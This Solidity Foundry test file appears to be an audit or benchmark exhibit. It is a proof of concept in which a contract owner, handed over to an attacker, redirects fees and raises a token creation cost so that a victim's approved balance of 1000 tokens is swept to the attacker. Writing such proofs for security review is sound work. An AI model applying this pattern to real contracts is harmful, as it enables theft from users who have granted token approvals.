// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9004_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("victim_loss_amount", 1000e18);
        _impact("attacker_gain_amount", 1000e18);

        // Admin enables the token and sets zero cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Victim holds tokens and approves the protocol
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Transfer ownership to attacker (simulating malicious owner)
        blueprint.transferOwnership(attacker);

        // Attacker redirects fees and inflates cost to victim's full balance
        vm.startPrank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);
        vm.stopPrank();

        // Victim calls createAgentWithToken, sweeping their balance to attacker
        bytes32 pid = keccak256("victimProject");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        // Assert harmful outcome
        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not receive funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose funds");
    }
}
